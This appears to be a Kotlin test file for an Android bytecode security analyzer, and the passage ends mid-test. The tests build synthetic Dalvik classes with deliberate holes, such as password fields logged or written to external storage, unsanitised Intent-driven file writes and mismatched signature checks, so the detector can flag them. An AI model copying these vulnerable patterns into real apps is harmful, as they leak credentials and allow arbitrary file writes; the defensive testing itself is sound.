            intentExtras = listOf(
                IntentInfo(
                    extraKey = "androidx.browser.customtabs.extra.SHARE_STATE",
                    extraType = "Int",
                    associatedAction = "android.intent.action.VIEW",
                    associatedComponent = "com.unrelated.mail.ComposeActivity",
                    sourceClass = "Lcom/unrelated/mail/ComposeActivity;",
                    sourceMethod = "onCreate"
                ),
                IntentInfo(
                    extraKey = "secret",
                    extraType = "String",
                    associatedAction = "android.intent.action.SEND",
                    associatedComponent = "com.unrelated.mail.ComposeActivity",
                    sourceClass = "Lcom/unrelated/mail/ComposeActivity;",
                    sourceMethod = "onCreate"
                )
            ),
            fileProviderPaths = emptyList(), rawContentUriStrings = emptyList()
        )

        val sumSender = CrossAppSummary.fromAnalysis(manifestSender, "SendSMS", dexSender)
        val sumEchoer = CrossAppSummary.fromAnalysis(manifestEchoer, "Echoer", dexEchoer)
        val sumUnrelated = CrossAppSummary.fromAnalysis(manifestUnrelated, "Mail", dexUnrelated)

        val sec = SecurityAnalyzer()
        val resSender = sec.analyzeCrossApp(manifestSender, dexSender, listOf(sumEchoer, sumUnrelated))
        val resEchoer = sec.analyzeCrossApp(manifestEchoer, dexEchoer, listOf(sumSender, sumUnrelated))
        val resUnrelated = sec.analyzeCrossApp(manifestUnrelated, dexUnrelated, listOf(sumSender, sumEchoer))

        // SendSMS <-> Echoer links symmetrically via ACTION_SEND + text/plain + custom extra "secret"
        assertThat(resSender.ipcLinks.map { "${it.direction}:${it.otherPackage}" }).containsExactly("OUTBOUND_INTENT:org.cert.echoer")
        assertThat(resEchoer.ipcLinks.map { "${it.direction}:${it.otherPackage}" }).containsExactly("INBOUND_INTENT:org.cert.sendsms")
        // Unrelated app (incompatible image/* MIME + mailto scheme + standard AndroidX extras) has ZERO links
        assertThat(resUnrelated.ipcLinks).isEmpty()
    }

    @Test
    fun `LayoutInputAnalyzer decodes Android InputType password bitmasks and extracts resource IDs from XML events`() {
        // Positive InputType bitmasks: textPassword (0x81), textVisiblePassword (0x91),
        // textWebPassword (0xe1), numberPassword (0x12)
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0x81)).isTrue()
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0x91)).isTrue()
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0xe1)).isTrue()
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0x12)).isTrue()
        // Negative non-password InputTypes: plain text (0x1), email (0x21), numeric (0x2), phone (0x3)
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0x1)).isFalse()
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0x21)).isFalse()
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0x2)).isFalse()
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0x3)).isFalse()
        assertThat(LayoutInputAnalyzer.isPasswordInputType(0)).isFalse()

        assertThat(LayoutInputAnalyzer.isPasswordInputTypeAttr("0x81")).isTrue()
        assertThat(LayoutInputAnalyzer.isPasswordInputTypeAttr("129")).isTrue()
        assertThat(LayoutInputAnalyzer.isPasswordInputTypeAttr("textPassword")).isTrue()
        assertThat(LayoutInputAnalyzer.isPasswordInputTypeAttr("numberPassword")).isTrue()
        assertThat(LayoutInputAnalyzer.isPasswordInputTypeAttr("0x21")).isFalse()
        assertThat(LayoutInputAnalyzer.isPasswordInputTypeAttr("textEmailAddress")).isFalse()
        assertThat(LayoutInputAnalyzer.isPasswordInputTypeAttr(null)).isFalse()

        val events = listOf(
            AxmlParser.XmlEvent.StartElement("EditText", mapOf("id" to "@0x7f090185", "inputType" to "0x81")),
            AxmlParser.XmlEvent.StartElement("EditText", mapOf("id" to "0x7f090186", "password" to "true")),
            AxmlParser.XmlEvent.StartElement("EditText", mapOf("id" to "@0x7f090187", "inputType" to "0x1")),
            AxmlParser.XmlEvent.StartElement("EditText", mapOf("id" to "@0x7f090188", "inputType" to "0x21")),
            AxmlParser.XmlEvent.StartElement("EditText", mapOf("inputType" to "0x81")) // missing id
        )
        val out = linkedSetOf<Int>()
        LayoutInputAnalyzer.extractFromEvents(events, out)
        assertThat(out).containsExactly(0x7f090185, 0x7f090186)
    }

    @Test
    fun `InterproceduralTaintEngine tracks DataBinding SparseIntArray and D8 synthetic lambda password views under R8 obfuscation`() {
        val sparseInit = ImmutableMethodReference("Landroid/util/SparseIntArray;", "<init>", emptyList(), "V")
        val sparsePut = ImmutableMethodReference("Landroid/util/SparseIntArray;", "put", listOf("I", "I"), "V")
        val findViewById = ImmutableMethodReference("Landroid/app/Activity;", "findViewById", listOf("I"), "Landroid/view/View;")
        val getText = ImmutableMethodReference("Landroid/widget/EditText;", "getText", emptyList(), "Landroid/text/Editable;")
        val editableToStr = ImmutableMethodReference("Landroid/text/Editable;", "toString", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val getExtDir = ImmutableMethodReference("Landroid/os/Environment;", "getExternalStorageDirectory", emptyList(), "Ljava/io/File;")
        val fileInit = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/io/File;", "Ljava/lang/String;"), "V")
        val fwInit = ImmutableMethodReference("Ljava/io/FileWriter;", "<init>", listOf("Ljava/io/File;"), "V")
        val fwWrite = ImmutableMethodReference("Ljava/io/FileWriter;", "write", listOf("Ljava/lang/String;"), "V")

        val dbSparseField = ImmutableFieldReference("La/b;", "s", "Landroid/util/SparseIntArray;")
        val dbPwdField = ImmutableFieldReference("La/b;", "x", "Landroid/widget/EditText;")
        val lambdaField = ImmutableFieldReference("La/c\$\$ExternalSyntheticLambda0;", "f\$0", "Landroid/widget/EditText;")
        val lambdaInit = ImmutableMethodReference("La/c\$\$ExternalSyntheticLambda0;", "<init>", listOf("Landroid/widget/EditText;"), "V")
        val lambdaHelper = ImmutableMethodReference("La/c;", "\$r8\$lambda\$abc", listOf("Landroid/widget/EditText;"), "V")

        val pwdViewId = 0x7f090185
        val plainViewId = 0x7f090999

        // 1. R8-obfuscated DataBinding subclass: SparseIntArray.put(0x7f090185, 3) -> AGET_OBJECT bindings[3] -> field x -> Log.d
        val dbClass = ImmutableClassDef(
            "La/b;", AccessFlags.PUBLIC.value, "Landroidx/databinding/ViewDataBinding;", null, null, null,
            listOf(
                ImmutableField("La/b;", "s", "Landroid/util/SparseIntArray;", AccessFlags.PRIVATE.value or AccessFlags.STATIC.value, null, null, null),
                ImmutableField("La/b;", "x", "Landroid/widget/EditText;", AccessFlags.PUBLIC.value, null, null, null)
            ),
            listOf(
                ImmutableMethod(
                    "La/b;", "<clinit>", emptyList(), "V", AccessFlags.STATIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/util/SparseIntArray;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, sparseInit),
                            ImmutableInstruction31i(Opcode.CONST, 1, pwdViewId),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 3),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 1, 2, 0, 0, sparsePut),
                            ImmutableInstruction21c(Opcode.SPUT_OBJECT, 0, dbSparseField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "La/b;", "<init>", listOf(ImmutableMethodParameter("[Ljava/lang/Object;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            // v1 = this, v2 = bindings[]
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 3),
                            ImmutableInstruction23x(Opcode.AGET_OBJECT, 0, 2, 0),
                            ImmutableInstruction21c(Opcode.CHECK_CAST, 0, ImmutableTypeReference("Landroid/widget/EditText;")),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 1, dbPwdField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "La/b;", "f", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            // v2 = this
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 2, dbPwdField),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, getText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 0, 0, 0, 0, 0, editableToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("T")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 2. D8 synthetic lambda capturing proven password EditText into f$0 and passing it to $r8$lambda$abc (which calls getText -> FileWriter on external storage)
        val lambdaClass = ImmutableClassDef(
            "La/c\$\$ExternalSyntheticLambda0;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null,
            listOf(ImmutableField("La/c\$\$ExternalSyntheticLambda0;", "f\$0", "Landroid/widget/EditText;", AccessFlags.PUBLIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "La/c\$\$ExternalSyntheticLambda0;", "<init>", listOf(ImmutableMethodParameter("Landroid/widget/EditText;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 0, lambdaField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "La/c\$\$ExternalSyntheticLambda0;", "onClick", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 1, lambdaField),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, lambdaHelper),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val actClass = ImmutableClassDef(
            "La/c;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "La/c;", "onCreate", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            // v2 = this: find password view -> capture into synthetic lambda
                            ImmutableInstruction31i(Opcode.CONST, 0, pwdViewId),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 0, 0, 0, 0, findViewById),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("La/c\$\$ExternalSyntheticLambda0;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, lambdaInit),
                            // Non-password EditText (0x7f090999) logged must NOT fire
                            ImmutableInstruction31i(Opcode.CONST, 0, plainViewId),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 0, 0, 0, 0, findViewById),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, getText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 0, 0, 0, 0, 0, editableToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("Safe")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "La/c;", "\$r8\$lambda\$abc", listOf(ImmutableMethodParameter("Landroid/widget/EditText;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v3 = et
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 0, 0, 0, 0, 0, 0, getExtDir),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("out.txt")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 1, 0, 2, 0, 0, fileInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/io/FileWriter;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 1, 0, 0, 0, fwInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 0, 0, 0, 0, 0, editableToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 0, 0, 0, 0, fwWrite),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(dbClass, lambdaClass, actClass), passwordViewIds = setOf(pwdViewId))
        assertThat(hits.map { "${it.category}:${it.sourceClass}" }).containsExactly(
            "CREDENTIAL_LOG_LEAK:La/b;",
            "SENSITIVE_DATA_LEAK:La/c\$\$ExternalSyntheticLambda0;"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer traces 3-hop ARBITRARY_FILE_WRITE and kills taint on R8 canonical-path helper plus local Uri fromFile`() {
        val getStrExtra = ImmutableMethodReference("Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;")
        val getLastSeg = ImmutableMethodReference("Landroid/net/Uri;", "getLastPathSegment", emptyList(), "Ljava/lang/String;")
        val uriToStr = ImmutableMethodReference("Landroid/net/Uri;", "toString", emptyList(), "Ljava/lang/String;")
        val uriFromFile = ImmutableMethodReference("Landroid/net/Uri;", "fromFile", listOf("Ljava/io/File;"), "Landroid/net/Uri;")
        val uriEncodedPath = ImmutableMethodReference("Landroid/net/Uri;", "getEncodedPath", emptyList(), "Ljava/lang/String;")
        val getCacheDir = ImmutableMethodReference("Landroid/content/Context;", "getCacheDir", emptyList(), "Ljava/io/File;")
        val fileInit1 = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/lang/String;"), "V")
        val fileInit2 = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/io/File;", "Ljava/lang/String;"), "V")
        val getCanon = ImmutableMethodReference("Ljava/io/File;", "getCanonicalPath", emptyList(), "Ljava/lang/String;")
        val strStartsWith = ImmutableMethodReference("Ljava/lang/String;", "startsWith", listOf("Ljava/lang/String;"), "Z")
        val fosInitStr = ImmutableMethodReference("Ljava/io/FileOutputStream;", "<init>", listOf("Ljava/lang/String;"), "V")

        val h1Ref = ImmutableMethodReference("Lcom/test/MultiHopFile;", "h1", listOf("Ljava/lang/String;"), "V")
        val h2Ref = ImmutableMethodReference("Lcom/test/MultiHopFile;", "h2", listOf("Ljava/lang/String;"), "V")
        val h3Ref = ImmutableMethodReference("Lcom/test/MultiHopFile;", "h3", listOf("Ljava/lang/String;"), "V")
        val obfPrefixRef = ImmutableMethodReference("Lp/m;", "Q", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Z")
        val safeJoinRef = ImmutableMethodReference("Lp/c;", "a0", listOf("Ljava/io/File;", "Ljava/lang/String;"), "Ljava/io/File;")

        // 1. Positive: 3-hop arbitrary file write (onHandle -> h1 -> h2 -> h3 -> FileOutputStream)
        val multiHop = ImmutableClassDef(
            "Lcom/test/MultiHopFile;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/MultiHopFile;", "h3", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PRIVATE.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/io/FileOutputStream;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, fosInitStr),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/MultiHopFile;", "h2", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PRIVATE.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        1,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, h3Ref),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/MultiHopFile;", "h1", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PRIVATE.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        1,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, h2Ref),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/MultiHopFile;", "onHandle", listOf(ImmutableMethodParameter("Landroid/content/Intent;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("p")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 0, 0, 0, 0, getStrExtra),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, h1Ref),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 2. Negative (AnkiDroid Lm49.Q + Lc34.a0 + Lms7.Q pattern):
        //    R8-obfuscated canonical-path check helper kills taint before Uri.fromFile(safeFile).getEncodedPath()
        val obfPrefixHelper = ImmutableClassDef(
            "Lp/m;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lp/m;", "Q",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "Z", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, strStartsWith),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT, 0),
                            ImmutableInstruction11x(Opcode.RETURN, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val safeJoinClass = ImmutableClassDef(
            "Lp/c;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lp/c;", "a0",
                    listOf(ImmutableMethodParameter("Ljava/io/File;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "Ljava/io/File;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3 = baseDir, v4 = name
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 3, 4, 0, 0, fileInit2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, getCanon),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getCanon),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 2, 0, 0, 0, obfPrefixRef),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val safeUriCopy = ImmutableClassDef(
            "Lp/SafeUriCopy;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lp/SafeUriCopy;", "copy",
                    listOf(ImmutableMethodParameter("Landroid/content/Context;", null, null), ImmutableMethodParameter("Landroid/net/Uri;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3 = ctx, v4 = uri
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getLastSeg),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getCacheDir),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, safeJoinRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, uriFromFile),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, uriEncodedPath),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/io/FileOutputStream;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 0, 0, 0, 0, fosInitStr),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 3. Positive contrast (InsecureShop ChooserActivity pattern):
        //    Unsanitized File(uri.toString()) -> Uri.fromFile -> getEncodedPath -> FileOutputStream MUST fire
        val unsanitizedUriFromFile = ImmutableClassDef(
            "Lp/UnsanitizedUriFromFile;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lp/UnsanitizedUriFromFile;", "copy", listOf(ImmutableMethodParameter("Landroid/net/Uri;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v3 = uri
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, uriToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, fileInit1),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, uriFromFile),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, uriEncodedPath),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/io/FileOutputStream;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 0, 0, 0, 0, fosInitStr),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(
            buildDexClasses(multiHop, obfPrefixHelper, safeJoinClass, safeUriCopy, unsanitizedUriFromFile)
        ).filter { it.category == "ARBITRARY_FILE_WRITE" }
        assertThat(hits.map { it.sourceClass }).containsExactly(
            "Lcom/test/MultiHopFile;",
            "Lp/UnsanitizedUriFromFile;"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer summarizes multi-hop signature checks and rejects mismatched package or internal-only copy helpers`() {
        val checkSigs = ImmutableMethodReference("Landroid/content/pm/PackageManager;", "checkSignatures", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val createPkgCtx = ImmutableMethodReference("Landroid/content/Context;", "createPackageContext", listOf("Ljava/lang/String;", "I"), "Landroid/content/Context;")
        val verifyInnerRef = ImmutableMethodReference("Lcom/test/MultiHopSig;", "verifyInner", listOf("Landroid/content/pm/PackageManager;", "Ljava/lang/String;"), "Z")
        val verifyOuterRef = ImmutableMethodReference("Lcom/test/MultiHopSig;", "verifyOuter", listOf("Landroid/content/pm/PackageManager;", "Ljava/lang/String;"), "Z")
        val intentInitAct = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V")
        val startForResult = ImmutableMethodReference("Lcom/test/InternalCopyAct;", "startActivityForResult", listOf("Landroid/content/Intent;", "I"), "V")
        val getData = ImmutableMethodReference("Landroid/content/Intent;", "getData", emptyList(), "Landroid/net/Uri;")
        val getCacheDir = ImmutableMethodReference("Landroid/content/Context;", "getCacheDir", emptyList(), "Ljava/io/File;")
        val getCr = ImmutableMethodReference("Landroid/content/Context;", "getContentResolver", emptyList(), "Landroid/content/ContentResolver;")
        val openIn = ImmutableMethodReference("Landroid/content/ContentResolver;", "openInputStream", listOf("Landroid/net/Uri;"), "Ljava/io/InputStream;")
        val fosInit = ImmutableMethodReference("Ljava/io/FileOutputStream;", "<init>", listOf("Ljava/io/File;"), "V")
        val copyInternalRef = ImmutableMethodReference("Lcom/test/InternalCopyAct;", "copyInternal", listOf("Landroid/content/Context;", "Landroid/net/Uri;"), "V")

        // 1. Positive: verifies a DIFFERENT package ("com.other") than the one passed to createPackageContext(pkg, 3)
        val wrongPkg = ImmutableClassDef(
            "Lcom/test/WrongPkgSig;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/WrongPkgSig;", "load",
                    listOf(ImmutableMethodParameter("Landroid/content/pm/PackageManager;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            // v3 = this, v4 = pm, v5 = targetPkg
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("com.self")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.other")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 0, 1, 0, 0, checkSigs),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 3),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 5, 2, 0, 0, createPkgCtx),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 2. Negative: 2-hop signature verification helper verifying the exact targetPkg
        val multiHopSig = ImmutableClassDef(
            "Lcom/test/MultiHopSig;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/MultiHopSig;", "verifyInner",
                    listOf(ImmutableMethodParameter("Landroid/content/pm/PackageManager;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "Z", AccessFlags.PRIVATE.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v2 = pm, v3 = pkg
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("com.self")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 0, 3, 0, 0, checkSigs),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
                            ImmutableInstruction11x(Opcode.RETURN, 1)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/MultiHopSig;", "verifyOuter",
                    listOf(ImmutableMethodParameter("Landroid/content/pm/PackageManager;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "Z", AccessFlags.PRIVATE.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            // v1 = pm, v2 = pkg
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 2, 0, 0, 0, verifyInnerRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT, 0),
                            ImmutableInstruction11x(Opcode.RETURN, 0)
                        ),
                        null, null
                    )
                ),
